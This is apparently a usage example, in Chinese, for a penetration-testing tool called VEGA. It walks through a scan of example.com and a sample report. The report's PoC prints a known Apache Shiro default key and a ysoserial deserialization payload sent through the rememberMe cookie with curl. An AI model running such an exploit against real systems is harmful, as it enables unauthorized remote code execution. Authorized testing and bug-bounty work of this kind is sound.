# 基础扫描流程示例

本示例演示如何使用 VEGA 对目标进行完整的漏洞扫描。

---

## 目标

- **目标**: `https://example.com`
- **目的**: 发现潜在的安全漏洞
- **时间**: 预计 30 分钟

---

## 步骤 1：启动 iFlow CLI

```bash
iflow
```

---

## 步骤 2：执行完整扫描

```
/scan https://example.com
```

VEGA 会自动执行以下流程：

```
[+] 开始扫描: https://example.com
[+] 创建工作目录: vega-workspace/bbh-example-com-20260331/

[Phase 1] 侦察阶段...
  - 子域名枚举: 发现 3 个子域名
  - 技术栈识别: Spring Boot, Vue.js, MySQL
  - JS 文件分析: 发现 15 个接口
  - 高危信号: 检测到 Shiro 框架

[Phase 1.5] 技术栈利用...
  - Shiro 密钥爆破: 尝试 256 个常用密钥...
  - [!] 发现 Shiro 默认密钥: kPH+bIxk5D2deZiIxcaaaA==
  - [!] 验证成功: 存在反序列化漏洞

[Phase 4] 生成报告...
  - 输出: penetration-test-report.md

[Phase 5] 复盘总结...
  - 更新知识库
  - 记录 Shiro 漏洞经验

[+] 扫描完成！发现 1 个 CRITICAL 漏洞
```

---

## 步骤 3：查看报告

```bash
cat vega-workspace/bbh-example-com-20260331/penetration-test-report.md
```

报告内容示例：

```markdown
# 渗透测试报告

## 摘要

- **目标**: https://example.com
- **测试时间**: 2026-03-31
- **发现漏洞数**: 1
- **最高严重性**: CRITICAL

---

## 漏洞列表

### VULN-001: Apache Shiro 反序列化远程代码执行

**严重性**: CRITICAL
**CVSS**: 9.8

**描述**:
目标使用 Apache Shiro 框架，存在默认密钥导致的反序列化漏洞。

**PoC**:
```bash
# 使用 ysoserial 生成 payload
java -jar ysoserial.jar CommonsCollections2 "touch /tmp/pwned" > payload.ser

# 发送恶意请求
curl -H "Cookie: rememberMe=$(base64 payload.ser)" https://example.com
```

**影响**:
攻击者可执行任意代码，获取服务器权限。

**修复建议**:
1. 更换 Shiro 密钥为强随机值
2. 升级 Shiro 到最新版本
3. 添加反序列化过滤器
```

---

## 步骤 4：深入测试（可选）

如果需要更深入的测试：

```
# IDOR 专项测试
/idor

# 信息泄露检测
/leak
```

---

## 步骤 5：复盘总结

```
/retro
```

VEGA 会自动总结本次测试经验，更新知识库。

---

## 输出文件

```
vega-workspace/
└── bbh-example-com-20260331/
    ├── recon/
    │   ├── assets.json
    │   ├── dns.txt
    │   └── tech-stack.txt
    ├── pocs/
    │   └── 001-shiro-rce.md
    ├── notes/
    │   └── target-profile.md
    └── penetration-test-report.md
```

---

## 下一步

- 提交漏洞报告到漏洞赏金平台
- 查看其他 [示例](../)
- 阅读 [使用手册](USAGE.md)
